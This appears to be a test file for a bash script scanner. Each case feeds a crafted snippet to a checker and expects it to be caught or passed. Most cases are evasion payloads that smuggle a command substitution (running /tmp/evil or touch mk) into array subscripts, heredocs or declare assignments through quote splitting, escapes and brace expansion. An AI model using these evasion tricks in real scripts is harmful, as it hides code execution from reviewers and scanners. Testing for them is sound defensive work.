hm hm_u $'cat <<B >/dev/null\n${ /tmp/evil; }\nB\n' caught 'a ${ command substitution' 'a funsub in an unquoted heredoc body'
hm hm_v $'cat <<B >/dev/null\n${| /tmp/evil; }\nB\n' caught 'a ${ command substitution' 'the ${| form in an unquoted body'
hm hm_w $'cat <<-B >/dev/null\n\t${ /tmp/evil; }\n\tB\n' caught 'a ${ command substitution' 'a tab-indented body of a <<- heredoc'
hm hm_x $'cat <<B >/dev/null\n${ /tmp/evil; }\n${x}\nB\n' caught 'a ${ command substitution' 'followed by an ordinary expansion line'
hm hm_y $'cat <<'"'"$'B'"'"$' >/dev/null\n${ /tmp/evil; }\nB\necho ok\n' ok - 'control: in a quoted-delimiter body it is data'
hm hm_z $'cat <<B >/dev/null\n${x} ${y:-a} ${#z} ${w%%b}\nB\necho ok\n' ok - 'control: ordinary expansions in an unquoted body'
# seat B, PR 449 round 4: a ${ cmd; } opener split by a backslash-newline on a code line
hm hm_za $'echo $\\\n{ /tmp/evil; }\n' caught 'a ${ command substitution' 'the $ and the { split by a continuation'
hm hm_zb $'echo ${\\\n /tmp/evil; }\n' caught 'a ${ command substitution' 'the ${ and its blank split by a continuation'
hm hm_zc $'echo ${\\\n| /tmp/evil; }\n' caught 'a ${ command substitution' 'the ${ and the | split by a continuation'
hm hm_zd $'echo "price: 5$"\necho $x\\\n+1\n' ok - 'control: a $ at the end of a string and an ordinary continuation'
# seat A, PR 449 round 4: bash reads << inside an assignment subscript a[x<<y ]=1 as an arithmetic shift, not a heredoc; the judge queued a fake heredoc and read the next lines as its body
hm hm_ze $'y() { :; }\na[x<<y ]=1\nz="\n'"'"$'"; /tmp/evil; z='"'"$'\n'"'"$'\ny\necho end\n' caught 'has a << inside a [ ] subscript' 'a fake heredoc from a shift in an assignment subscript'
hm hm_zf $'a[x<<y ]+=1\nz=1\n' caught 'has a << inside a [ ] subscript' 'the += form'
hm hm_zg $'z=1 a[x<<y ]=1\nz=1\n' caught 'has a << inside a [ ] subscript' 'after another assignment'
hm hm_zh $'cat <<EOF\n[ not a subscript\nEOF\necho "$((1<<2))"\n' caught 'a << inside' 'control-ish: a $(( )) shift is already refused'
hm hm_zi $'[ a = b ] && cat <<EOF\nx\nEOF\necho ok\n' ok - 'control: a closed [ ] test before a heredoc'
# seat A, PR 449 round 5: an assignment subscript spans physical lines (a newline or a backslash-newline inside a[ ... ]), and a # inside it is no comment: default deny for a NAME[ subscript left open at the end of a line, for a # inside one, and for a line that starts with # while one is open
hm hm_zj $'y() { :; }\na[x\\\n<<y ]=1\nz="\n'"'"$'"; /tmp/evil; z='"'"$'\n'"'"$'\ny\necho end\n' caught 'assignment subscript' 'a subscript spanning a backslash-newline'
hm hm_zk $'y() { :; }\na[x\n<<y ]=1\nz="\n'"'"$'"; /tmp/evil; z='"'"$'\n'"'"$'\ny\necho end\n' caught 'assignment subscript' 'a subscript spanning a newline'
hm hm_zl $'b=2 a[x\n<<y ]=1\nz=1\n' caught 'assignment subscript' 'after another assignment'
hm hm_zm $'declare -A a\na[k #]=1; /tmp/evil\necho end\n' caught 'assignment subscript' 'a # inside an assignment subscript is no comment'
hm hm_zn $'declare -A a\na[k #]=1 /tmp/evil\necho end\n' caught 'assignment subscript' 'the temp-env form'
hm hm_zo $'declare -A a\na[k\n#]=1; /tmp/evil\necho end\n' caught 'assignment subscript' 'a line starting with # inside an open subscript'
hm hm_zp $'a[1]=1\nb[$i]+=2\nx=${a[1]}\n[ a = b ] && echo ok\necho "a[ b ]"\n# a [ comment\n' ok - 'control: balanced subscripts, a test, a quoted [ and a comment with [ are untouched'
# seat A, PR 449 round 6: a ] inside a $( ) or backticks inside an assignment subscript does not end the subscript
hm hm_zq $'declare -A a\na[$(echo ]) #]=1; /tmp/evil\necho end\n' caught 'assignment subscript' 'a ] in a $( ) inside the subscript, then a #'
hm hm_zr $'declare -A a\ny() { :; }\na[$(echo ])\n<<y ]=1\nz="\n'"'"$'"; /tmp/evil; z='"'"$'\n'"'"$'\ny\necho end\n' caught 'assignment subscript' 'a ] in a $( ) inside the subscript, then a << on the next line'
hm hm_zs $'declare -A a\ny() { :; }\na[`echo ]`\n<<y ]=1\nz="\n'"'"$'"; /tmp/evil; z='"'"$'\n'"'"$'\ny\necho end\n' caught 'assignment subscript' 'the same with backticks'
hm hm_zt $'declare -A a\na[(echo ]) #]=1; /tmp/evil\necho end\n' caught 'assignment subscript' 'the same with a ( ) group'
hm hm_zu $'a[$(echo x)]=1\nb[`echo y`]=2\nc[1]=3\necho ok\n' caught 'holds a substitution' 'substitutions inside a closed subscript are refused (default deny, a reviewed waiver per line)'
# seat B, PR 449 round 6: NAME[ is an assignment subscript also right after a ) (a case pattern) or any other character
hm hm_zv $'case x in x)a[k #]=1 /tmp/evil\n;;esac\n' caught 'assignment subscript' 'a subscript right after the ) of a case pattern'
hm hm_zw $'if true;then a[k #]=1 /tmp/evil;fi\n' caught 'assignment subscript' 'after then;'
hm hm_zx $'{ a[k #]=1 /tmp/evil; }\n' caught 'assignment subscript' 'in a { } group'
# seat A, PR 449 round 7: a continuation between the name and the [ of an assignment subscript (a\<nl>[x #]=1)
hm hm_zy $'declare -A a\na\\\n[x #]=1; /tmp/evil\necho end\n' caught 'assignment subscript' 'a name, a continuation, then the [ at the start of the next line'
hm hm_zz $'declare -A a\na\\\n[x\n#]=1; /tmp/evil\necho end\n' caught 'assignment subscript' 'the multi-line form'
hm hm_zza $'declare -A a\na\\\n[$(echo ]) #]=1; /tmp/evil\necho end\n' caught 'assignment subscript' 'with a nested ] after the continuation'
hm hm_zzb $'declare -A a\nb=1 a\\\n[k #]=1 /tmp/evil\necho end\n' caught 'assignment subscript' 'after another assignment'
hm hm_zzc $'echo x \\\n[ ok ]\necho y\n' ok - 'control: an ordinary continuation before a [ that follows no name'
# DEFAULT DENY (advisor Oct 18, closing the builtin-evaluated-subscript class): a NAME[ whose subscript text holds a substitution ($( , ${ , a backtick, \$ or a backslash-backtick) is refused in a LISTED shell script
# wherever it sits (code, quotes, a string assignment, a comment: the listed text is scanned raw), waivable by a reviewed line-bound `deny` exception. Builtins evaluate such a string as an arithmetic subscript at run time.
sb() { local d; d=$(crr "$1" "${H}$2"); expm "$3" "$d" "$4" "subscript: $5"; }
sb sb_a $'printf -v '"'"$'a[$(/tmp/evil)]'"'"$' x\n' caught 'holds a substitution' "printf -v with a single-quoted subscript"
sb sb_b $'let '"'"$'a[$(/tmp/evil)]'"'"$'\n' caught 'holds a substitution' 'let'
sb sb_c $'read '"'"$'a[$(/tmp/evil)]'"'"$' <<< x\n' caught 'holds a substitution' 'read'
sb sb_d $'[[ -v '"'"$'a[$(/tmp/evil)]'"'"$' ]]\n' caught 'holds a substitution' '[[ -v ]]'
sb sb_e $'typeset -n r='"'"$'a[$(/tmp/evil)]'"'"$'\n' caught 'holds a substitution' 'typeset -n'
sb sb_f $'x='"'"$'a[$(/tmp/evil)]'"'"$'; echo ${!x}\n' caught 'holds a substitution' 'a string assignment used through ${!x}'
sb sb_g $'echo $(( '"'"$'a[$(/tmp/evil)]'"'"$' ))\n' caught 'holds a substitution' 'inside $(( ))'
sb sb_h $'printf -v "a[\\$(/tmp/evil)]" x\n' caught 'holds a substitution' 'escaped in double quotes'
sb sb_i $'printf -v a[\\$\\(/tmp/evil\\)] x\n' caught 'holds a substitution' 'escaped bare'
sb sb_j $'a[`/tmp/evil`]=1\n' caught 'holds a substitution' 'backticks in a bare assignment subscript'
sb sb_k $'echo "${pids[${#pids[@]}-1]}"\n' caught 'holds a substitution' 'a ${ inside a subscript'
sb sb_l $'# a comment mentioning a[$(x)] is scanned raw like the rest of a listed script\n' caught 'holds a substitution' 'a NAME[ in a COMMENT line is refused (pinned: the listed text is scanned raw)'
sb sb_m $'[ "$(echo a)" = a ] && echo ok\n[[ -n "$(echo b)" ]] && echo ok\nx=(1 2); echo "${x[1]} ${x[@]}"\na[$i]=1\na[1]=$(echo c)\necho ok\n' caught 'holds a substitution' 'tests are not exempt (a reviewed waiver per line): tests with substitutions, ordinary subscripts, a substitution outside the subscript'
sb sb_n $'a[1]=1\nb[$((1+1))]=2\necho "${a[1]}"\necho ok\n' caught 'holds a substitution' 'arithmetic in a subscript is refused too (a \$(( that does not close as arithmetic is a command substitution); a real one needs a reviewed line waiver'
# seat B, PR 452 round 1: the opener built from quotes or escapes, and a subscript that starts with a substitution without a NAME before the [
sb sb_o $'let '"'"$'a[$'"'"$''"'"$'(/usr/bin/touch mk)]'"'"$'\n' caught 'builds a substitution opener' 'the opener split by adjacent single quotes ($'"''"'()'
sb sb_p $'printf -v '"'"$'a[$'"'"$''"'"$'(/bin/sh -c /usr/bin/touch\\ mk)]'"'"$' x\n' caught 'builds a substitution opener' 'printf -v with a split opener running /bin/sh -c'
sb sb_q $'let "a[$""(/usr/bin/touch mk)]"\n' caught 'builds a substitution opener' 'the opener split by adjacent double quotes'
sb sb_r $'let $'"'"$'a[\\x24(/usr/bin/touch mk)]'"'"$'\n' caught 'builds a substitution opener' 'an ANSI-C hex escape builds the $'
sb sb_s $'let $'"'"$'a[\\x60/usr/bin/touch mk\\x60]'"'"$'\n' caught 'builds a substitution opener' 'an ANSI-C hex escape builds the backtick'
sb sb_t $'let a[$'"'"$'\\x24\\x28/usr/bin/touch mk)'"'"$']\n' caught 'builds a substitution opener' 'an ANSI-C string builds the whole opener'
sb sb_u $'x=$'"'"$'\\044(/usr/bin/touch mk)'"'"$'; let "a[$x]"\n' caught 'builds a substitution opener' 'an ANSI-C octal escape'
sb sb_v $'let '"'"$'a'"'"$'[\\$\\(/usr/bin/touch\\ mk\\)]\n' caught 'holds a substitution' 'a quote between the name and [ with an escaped opener'
sb sb_x $'n=a; x="$n"'"'"$'[$(/usr/bin/touch mk)]'"'"$'; let "$x"\n' caught 'holds a substitution' 'a name built by an expansion, the subscript text starts with the opener'
sb sb_y $'if [ ${#arr[@]} -gt 0 ]; then echo "${#arr[@]}"; fi\n[[ ${X:-} =~ ^[0-9]+$ ]] && echo ok\n[ "$(echo a)" = a ]\necho ok\n' caught 'holds a substitution' 'tests are not exempt (a reviewed waiver per line): a length expansion in a test, [[ ${X} ]], a quoted substitution in a test'
sb sb_z $'echo $'"'"$'plain\\n text'"'"$' $"msg" '"'"$''"'"$' ""\necho ok\n' ok - 'control: ANSI-C with plain escapes, $"..." and empty strings are untouched'
# seat A, PR 452 round 1: a nested subscript's ] before the opener; a quote, backslash or } before the [; a continuation between NAME and [ or between [ and the opener
sb sb_aa $'let '"'"$'a[b[0]+$(/usr/bin/touch mk)]'"'"$'\n' caught 'holds a substitution' 'a nested subscript closes before the opener'
sb sb_ab $'printf -v '"'"$'a[b[1]$(/usr/bin/touch mk)]'"'"$' x\n' caught 'holds a substitution' 'the opener right after a nested ]'
sb sb_ac $'x='"'"$'a[c[0]*0+`/usr/bin/touch mk`]'"'"$'; echo ${!x}\n' caught 'holds a substitution' 'backticks after a nested subscript, through ${!x}'
sb sb_ad $'printf -v "a""[\\$(/usr/bin/touch mk)]" x\n' caught 'holds a substitution' 'a name quote-split from the [ with an escaped opener'
sb sb_ae $'printf -v '"'"$'a'"'"$''"'"$'[$(/usr/bin/touch mk)]'"'"$' x\n' caught 'holds a substitution' 'adjacent single-quoted parts, the subscript starts with the opener'
sb sb_af $'let "a"'"'"$'[$(/usr/bin/touch mk)]'"'"$'\n' caught 'holds a substitution' 'a double-quoted name then a single-quoted subscript'
sb sb_ag $'printf -v a\\[\\$\\(/usr/bin/touch\\ mk\\)\\] x\n' caught 'holds a substitution' 'every character backslash-escaped'
sb sb_ah $'n=a; printf -v "${n}[\\$(/usr/bin/touch mk)]" x\n' caught 'holds a substitution' 'a name from a parameter expansion, then [ and an escaped opener'
sb sb_ai $'printf -v a\\\n[\\$\\(/usr/bin/touch\\ mk\\)] x\n' caught 'holds a substitution' 'a continuation between the name and the ['
sb sb_aj $'printf -v '"'"$'a['"'"$'\\\n'"'"$'$(/usr/bin/touch mk)]'"'"$' x\n' caught 'holds a substitution' 'a continuation between the [ and the quoted opener'
sb sb_ak $'[ "${#a[@]}" -gt 0 ] && echo ok\necho "done"\n' caught 'holds a substitution' 'tests are not exempt (a reviewed waiver per line): a length expansion in a test'
# seat B, PR 452 round 2: a quoted or split name with a non-opener character between the [ and the opener
sb sb_al $'let "a"'"'"$'[x$(/usr/bin/touch mk)]=1'"'"$'\n' caught 'holds a substitution' 'a quoted name, a character before the opener'
sb sb_am $'let a'"'"$'[0$(/usr/bin/touch mk)]=1'"'"$'\n' caught 'holds a substitution' 'a digit before the opener'
sb sb_an $'let '"'"$'a'"'"$'"[x"'"'"$'$(/usr/bin/touch mk)]=1'"'"$'\n' caught 'holds a substitution' 'the [ in a different quoted part than the opener'
sb sb_ao $'printf -v "a"'"'"$'[ x$(/usr/bin/touch mk)]'"'"$' %s 1\n' caught 'holds a substitution' 'a blank after the [ and a character before the opener'
sb sb_ap $'echo [ok]; [ -n "$(echo b)" ] && echo ok; if [ "$(echo c)" = c ]; then echo ok; fi; [[ -n "$(echo d)" ]]\n' caught 'holds a substitution' 'tests are not exempt (a reviewed waiver per line): test commands with substitutions (the [ is at a command position and followed by a blank)'
# seat A, PR 452 round 2: a quote, escape or brace between the name and the [ (static quoting and brace expansion build the name), with a non-opener prefix or a quote switch after the [
sb sb_aq $'let a"["'"'"$'$(/usr/bin/touch MARK)]'"'"$'\n' caught 'holds a substitution' 'a"[" then a single-quoted opener'
sb sb_ar $'let a'"'"$'['"'"$'"\\$(/usr/bin/touch MARK)]"\n' caught 'holds a substitution' "a'[' then a double-quoted escaped opener"
sb sb_as $'let a\\['"'"$'$(/usr/bin/touch MARK)]'"'"$'\n' caught 'holds a substitution' 'a backslash-escaped [ then a quoted opener'
sb sb_at $'let a\\[0+'"'"$'$(/usr/bin/touch MARK)]'"'"$'\n' caught 'holds a substitution' 'an escaped [ and a prefix before the opener'
sb sb_au $'let '"'"$'a'"'"$'[0+'"'"$'$(/usr/bin/touch MARK)]'"'"$'\n' caught 'holds a substitution' 'a quoted name, [ and a prefix'
sb sb_av $'let "a"[0+\\$\\(/usr/bin/touch\\ MARK\\)]\n' caught 'holds a substitution' 'a quoted name, [ , a prefix and an escaped opener'
sb sb_aw $'printf -v "a"[0+'"'"$'`/usr/bin/touch MARK`]'"'"$' z\n' caught 'holds a substitution' 'backticks after a prefix'
sb sb_ax $'let a{[,[}'"'"$'$(/usr/bin/touch MARK)]'"'"$'\n' caught 'holds a substitution' 'a brace expansion builds the [ '
sb sb_ay $'let a{\\[,\\[}'"'"$'$(/usr/bin/touch MARK)]'"'"$'\n' caught 'holds a substitution' 'a brace expansion of escaped ['
sb sb_az $'printf -v a{\\[,}'"'"$'$(/usr/bin/touch MARK)]'"'"$' z z\n' caught 'holds a substitution' 'a brace expansion with an empty alternative'
sb sb_ba $'let a{"[",x}'"'"$'$(/usr/bin/touch MARK)]'"'"$'\n' caught 'holds a substitution' 'a quoted [ inside a brace expansion'
# seat A, PR 452 round 3: a brace expansion builds a[[ and the test-command exemption skipped both brackets
sb sb_bb $'let a{[[,}'"'"$'$(/usr/bin/touch MARK)]]'"'"$'\n' caught 'holds a substitution' 'a{[[,} builds a[[ ; the exemption must not skip it'
sb sb_bc $'printf -v a{[[,}'"'"$'$(/usr/bin/touch MARK)]]'"'"$' %s 1\n' caught 'holds a substitution' 'the same through printf -v'
sb sb_bd $'read a{[[,}'"'"$'$(/usr/bin/touch MARK)]]'"'"$' <<< 1 || true\n' caught 'holds a substitution' 'the same through read'
sb sb_be $'let a{[[,}0+'"'"$'$(/usr/bin/touch MARK)]]'"'"$'\n' caught 'holds a substitution' 'with a prefix before the opener'
sb sb_bf $'{ [ -n "$(echo a)" ]; }\nif [[ "$(echo b)" = b ]]; then echo ok; fi\n(( 1 )) && [[ -n "$(echo c)" ]] && echo ok\n' caught 'holds a substitution' 'tests are not exempt (a reviewed waiver per line): a group before a test, [[ ]] after if, [[ ]] after &&'
# seat A, PR 452 round 4: $! expands to nothing or a PID, so the ! before [ is no command position when a $ precedes it
sb sb_bg $'let "a$![ "'"'"$'$(/usr/bin/touch MARK) ]'"'"$'\n' caught 'holds a substitution' '$![ : the ! ends $!'
sb sb_bh $'let "a$![ "'"'"$'`/usr/bin/touch MARK` ]'"'"$'\n' caught 'holds a substitution' 'the same with backticks'
sb sb_bi $'sleep 0 & let "a$![ "'"'"$'$(/usr/bin/touch MARK) ]'"'"$'\n' caught 'holds a substitution' 'with a background job'
sb sb_bj $'declare -n r="a$![ "'"'"$'$(/usr/bin/touch MARK) ]'"'"$'; : "$r"\n' caught 'holds a substitution' 'through a nameref'
sb sb_bk $'let "a$$[ "'"'"$'$(/usr/bin/touch MARK) ]'"'"$'\n' caught 'holds a substitution' 'the PID of the shell before the ['
sb sb_bl $'if ! [ -n "$(echo a)" ]; then echo ok; fi\nx=$([ -n y ] && echo z)\n' caught 'holds a substitution' 'tests are not exempt (a reviewed waiver per line): a real negated test, and a test inside $( ) without a substitution in it'
# seat B, PR 452 round 5: [ ... ]= inside a compound assignment a=( [ '...' ]=1 ) is a subscript after a blank or (; a bracket expression whose closing ] is directly followed by = is never a test
sb sb_bm $'a=( [ '"'"$'$(/usr/bin/touch M1)'"'"$' ]=1 )\n' caught 'holds a substitution' 'a compound assignment element after a blank'
sb sb_bn $'a=([ '"'"$'$(/usr/bin/touch M1)'"'"$' ]=1)\n' caught 'holds a substitution' 'right after the ('
sb sb_bo $'a=(x [ '"'"$'$(/usr/bin/touch M1)'"'"$' ]=1 )\n' caught 'holds a substitution' 'after another element'
sb sb_bp $'declare -a a; a=( [ '"'"$'x$(/usr/bin/touch M1)'"'"$' ]+=1 )\n' caught 'holds a substitution' 'the += form with a prefix'
sb sb_bq $'if [ a = b ]; then echo ok; fi\n[ -n x ] && [ y = y ]\n[[ a == b ]]\na=( [0]=1 [1]=2 )\n' ok - 'control: tests whose ] is followed by ; or a blank or &&, and plain compound elements'
# seat A, PR 452 round 6: a ] inside ${x//]/} (or ${x%]}, ${x#]}) is not the closing bracket; any ]= or ]+= later on the line makes an earlier [ a candidate subscript (scanned), never a test
sb sb_br $'a=( [ '"'"$'$(/usr/bin/touch MARK)'"'"$' ${x//]/} ]=1 )\n' caught 'holds a substitution' 'a ] inside ${x//]/} before the real closing ]'
sb sb_bs $'a=( [ '"'"$'$(/usr/bin/touch MARK)'"'"$'${x%]} ]=1 )\n' caught 'holds a substitution' 'a ] inside ${x%]}'
sb sb_bt $'a=( [ '"'"$'$(/usr/bin/touch MARK)'"'"$' ${x#]} ]=1 )\n' caught 'holds a substitution' 'a ] inside ${x#]}'
sb sb_bu $'[ -n x ] && [ y = y ]\nif [ a = b ]; then echo ok; fi\nb[1]=2; [ -n "$b" ] && echo ok\n' ok - 'control: tests, and a later ]= on another line or after a test that holds no substitution'
# seat A, PR 452 round 7: a [ left unclosed at the end of its logical line is never a test (a test does not span lines): in a compound assignment bash reads the subscript across the newline
sb sb_bv $'a=( [ '"'"$'$(/usr/bin/touch MARK)'"'"$'\n]=1 )\n' caught 'holds a substitution' 'the ]= on the next physical line'
sb sb_bw $'a=(\n[ '"'"$'$(/usr/bin/touch MARK)'"'"$'\n]=1\n)\n' caught 'holds a substitution' 'every element on its own line'
sb sb_bx $'a=( [ "`/usr/bin/touch MARK`"\n]+=1 )\n' caught 'holds a substitution' 'backticks and +='
sb sb_by $'if [ -n x ]; then\n  echo ok\nfi\n[[ -n y ]] &&\n  echo ok\n' ok - 'control: tests closed on their own line, with the && continuing on the next'
# seat B, PR 452 round 8: a ] inside ${x//]/} (or a quoted span) counted as the matching bracket while the real ]= sits on the next physical line: the exemption needs the matching ] to be followed by a blank, ; & | ) or the end of the line
sb sb_bz $'a=( [ '"'"$'$(/usr/bin/touch MARK)'"'"$' ${x//]/}\n]=1 )\n' caught 'holds a substitution' 'a ] inside ${x//]/} on the first line, ]= on the next'
sb sb_ca $'a=( [ '"'"$'$(/usr/bin/touch MARK)'"'"$' "${x//]/}"\n]=1 )\n' caught 'holds a substitution' 'the same inside double quotes'
sb sb_cb $'a=( [ '"'"$'$(/usr/bin/touch MARK)'"'"$' ${x%]}\n]=1 )\n' caught 'holds a substitution' 'a ] inside ${x%]}'
sb sb_cc $'[ -n "$(echo a)" ] && echo ok\n[ -n "$(echo b)" ];\n[ -n "$(echo c)" ]|| echo ok\n( [ -n "$(echo d)" ] )\n' caught 'holds a substitution' 'tests are not exempt (a reviewed waiver per line): tests whose matching ] is followed by a blank, ; | or )'
# seat B, PR 452 round 9 (the cap): the exemption's escape-aware bracket count can be fooled by a ] followed by a blank inside ${x//] /}: advisor ruling: DROP the test-command exemption entirely (fail closed): every [ is scanned, a real test that holds a substitution needs a reviewed waiver
sb sb_cd $'a=( [ '"'"$'$(/usr/bin/touch MARK)'"'"$' ${x//] /}\n]=1 )\n' caught 'holds a substitution' 'a ] followed by a blank inside ${x//] /} then ]= on the next line'
sb sb_ce $'[ "$(echo a)" = a ] && echo ok\n' caught 'holds a substitution' 'a real test that holds a substitution is refused (needs a waiver): no exemption'
sb sb_cf $'[[ -n "$(echo b)" ]] && echo ok\n' caught 'holds a substitution' 'the same for [[ ]]'
sb sb_cg $'if [ "${#a[@]}" -gt 0 ]; then echo ok; fi\n' caught 'holds a substitution' 'a ${#a[@]} in a test is refused too (no exemption, a reviewed waiver)'
sb sb_ch $'[ -n x ] && echo ok\n[[ a == b ]] || echo ok\nif [ -f /etc/hosts ]; then echo "$((1+1))"; fi\nx=(1 2); echo "${x[0]}"\n' ok - 'control: tests, arithmetic and a plain array element with no substitution in any bracket are untouched'
# seat B, PR 452 fix check: a ] inside a QUOTED span closes the raw bracket count early while bash's subscript parser skips quoted text and keeps reading
sb sb_ci $'let '"'"$'a["]"$(/usr/bin/touch mk)]=1'"'"$'\n' caught 'holds a substitution' 'a double-quoted ] before the opener'
sb sb_cj $'printf -v '"'"$'a["]"$(/usr/bin/touch mk)]'"'"$' z\n' caught 'holds a substitution' 'printf -v'
sb sb_ck $'read '"'"$'a["]"$(/usr/bin/touch mk)]'"'"$' <<<1\n' caught 'holds a substitution' 'read'
sb sb_cl $'let '"'"$'a["]"`/usr/bin/touch mk`]=1'"'"$'\n' caught 'holds a substitution' 'backticks'
sb sb_cm $'let a['"'"$']'"'"$'$(/usr/bin/touch mk)]=1\n' caught 'holds a substitution' 'a single-quoted ]'
sb sb_cn $'x=(1 2); echo "${x[0]}" "a]b"; [ "a]b" = c ] || echo ok\n' ok - 'control: a quoted ] with no opener anywhere in the brackets'
# seat B, PR 452 narrow verification: an ESCAPED quote inside a double-quoted word becomes a real quote for the builtin that parses the subscript: \"]\" hides the ]
sb sb_co $'let "a[\\"]\\"\\$(/usr/bin/touch mk)]=1"\n' caught 'holds a substitution' 'an escaped double-quoted ] before the opener'
sb sb_cp $'let "a[\\'"'"$'] \\'"'"$'\\$(/usr/bin/touch mk)]=1"\n' caught 'holds a substitution' 'an escaped single-quoted ] before the opener'
sb sb_cq $'printf -v "a[\\"]\\"\\$(/usr/bin/touch mk)]" z\n' caught 'holds a substitution' 'printf -v'
sb sb_cr $'let "a[\\"]\\"`/usr/bin/touch mk`]=1"\n' caught 'holds a substitution' 'backticks'
sb sb_cs $'echo "x=\\"a]b\\" y"; [ -n "a\\"b" ] && echo ok\n' ok - 'control: escaped quotes in plain strings with no opener in any bracket'
# seat A, PR 452 narrow verification (the class, closed by default deny): ANY backslash inside a bracket makes the position of its closing ] unreliable (an outer double-quoted word turns \" into a quote and \\] into an escaped ]): an opener anywhere later on the line then refuses it
sb sb_ct $'let "a[\\"]\\$(/usr/bin/touch mk)\\"]=1"\n' caught 'holds a substitution' 'a[\\"]\\$( ... \\"] inside an outer double-quoted word'
sb sb_cu $'let "a[\\\\]\\$(/usr/bin/touch mk)]=1"\n' caught 'holds a substitution' 'an escaped backslash then ]'
sb sb_cv $'printf -v "a[\\"]\\$(/usr/bin/touch mk)\\"]" z\n' caught 'holds a substitution' 'printf -v'
sb sb_cw $'printf -v "a[\\\\]\\$(/usr/bin/touch mk)]" z\n' caught 'holds a substitution' 'printf -v with an escaped backslash'
sb sb_cx $'let "a[\\"]\\`/usr/bin/touch mk\\`\\"]=1"\n' caught 'holds a substitution' 'backticks'
sb sb_cy $'x=(1 2); echo "${x[0]}" "a\\]b" \\[ok\\]; [ -n "a" ] && echo ok\n' ok - 'control: a backslash near brackets with no opener anywhere after on the line'
sb sb_cz $'let a[\\"\\\\"]\\$(/usr/bin/touch mk)"]\n' caught 'holds a substitution' 'escaped quote then double backslash, outer quote closes late'
sb sb_da $'let a[\\"x\\\\"]\\$(/usr/bin/touch mk)"]\n' caught 'holds a substitution' 'same with text before the double backslash'
sb sb_db $'let a[\\"\\\\"]\\`/usr/bin/touch mk\\`"]\n' caught 'holds a substitution' 'backtick form'
sb sb_dc $'let a[\\"\\\\"]"\\$(/usr/bin/touch mk)"]\n' caught 'holds a substitution' 'opener inside the later quote'
sb sb_dd $'let '"'"$'a[$((/usr/bin/touch mk) )]=1'"'"$'\n' caught 'holds a substitution' '$(( that does not close as arithmetic is a command substitution'
sb sb_de $'printf -v '"'"$'a[$((/usr/bin/touch mk);id)]'"'"$' z\n' caught 'holds a substitution' 'printf -v, $(( then ;'
sb sb_df $'read '"'"$'a[$((/usr/bin/touch mk) )]'"'"$' <<< x\n' caught 'holds a substitution' 'read'
sb sb_dg $'[[ -v '"'"$'a[$((/usr/bin/touch mk)|(id))]'"'"$' ]]\n' caught 'holds a substitution' '[[ -v, closes with ))'
sb sb_dh $'let a[$((i+1))]=2\n' caught 'holds a substitution' 'even real arithmetic in a subscript is refused (default deny; waive by line)'
sb sb_di $'i=1; x=$((i+1)); echo "$x"; [ -n "$x" ] && echo ok\n' ok - 'control: arithmetic outside any bracket'
dc() { local d; d=$(crr "$1" "${H}$2"); expm "$3" "$d" "$4" "declare-family compound assignment: $5"; }
dc dc_a $'declare -a '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'declare -a, single-quoted, $( )'
dc dc_b $'local -a '"'"$'a=(x `/usr/bin/touch mk`)'"'"$'\n' caught 'compound assignment' 'local, backticks'
dc dc_c $'typeset -a "a=(x \\$(/usr/bin/touch mk))"\n' caught 'compound assignment' 'typeset, escaped $ in double quotes'
dc dc_d $'readonly -a '"'"$'a=(x ${y:-z})'"'"$'\n' caught 'compound assignment' 'readonly, ${ }'
dc dc_e $'export -a '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'export'
dc dc_f $'declare -A '"'"$'m=([k]=$(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'declare -A, an associative element'
dc dc_g $'declare -a "a="'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'quotes between = and ('
dc dc_h $'declare -a a+='"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'append form +='
dc dc_i $'declare -a arr=(1 2 3)\nlocal -a files=("$@")\nexport XX=1\nlocal n=$(date +%s)\necho ok\n' ok - 'control: unquoted compound assignments with no opener after the (, and an opener on its own line'
dc dc_j $'x=$(date +%s); declare -a a=(1 2)\necho "$x"\n' ok - 'control: an opener BEFORE the =( on the line'
dc dc_k $'declare -a '"'"$'a=(x $'"'"$'"(/usr/bin/touch mk))"\n' caught 'compound assignment' 'opener split across a quote boundary ($ in one segment, ( in the next)'
dc dc_l $'declare -a '"'"$'a=(x '"'"$'"$"'"'"$'(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'opener split: a double-quoted $ between single-quoted parts'
dc dc_m $'declare -a '"'"$'a=(x '"'"$'$"(/usr/bin/touch mk))"\n' caught 'compound assignment' 'opener split with a $"..." segment'
dc dc_n $'declare -a "a=${e}(x \\$(/usr/bin/touch mk))"\n' caught 'compound assignment' 'an expansion between = and ('
dc dc_o $'declare -a a=$e'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'a bare $e between = and ('
dc dc_p $'declare -a a=$'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' "$'...' value"
dc dc_q $'declare -a a=$(:)'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'a substitution between = and ('
dc dc_r $'declare -a '"'"$'a=(x <(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'process substitution <( as the opener'
dc dc_s $'declare -a '"'"$'a=(x >(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'process substitution >( as the opener'
dc dc_t $'de'"'"$''"'"$'clare -a '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'builtin name split by an empty quote pair'
dc dc_u $'de\\clare -a '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'builtin name split by a backslash'
dc dc_v $'loc\\al -a '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'local split by a backslash'
dc dc_w $'declare -a a=\\(x\\ $\\(/usr/bin/touch mk\\)\\)\n' caught 'compound assignment' 'pure-escape form: $\\( and \\( split by backslashes'
dc dc_x $'declare -a '"'"$'a=(x $'"'"$'\\('"'"$'/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'quoted, the opener split by \\( '
dc dc_y $'declare -a a=\\(x\\ $\\{y:-z\\}\\)\n' caught 'compound assignment' '${ split by a backslash'
dc dc_z $'declare -a '"'"$'a=(x <'"'"$'\\('"'"$'/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' '<( split by a backslash'
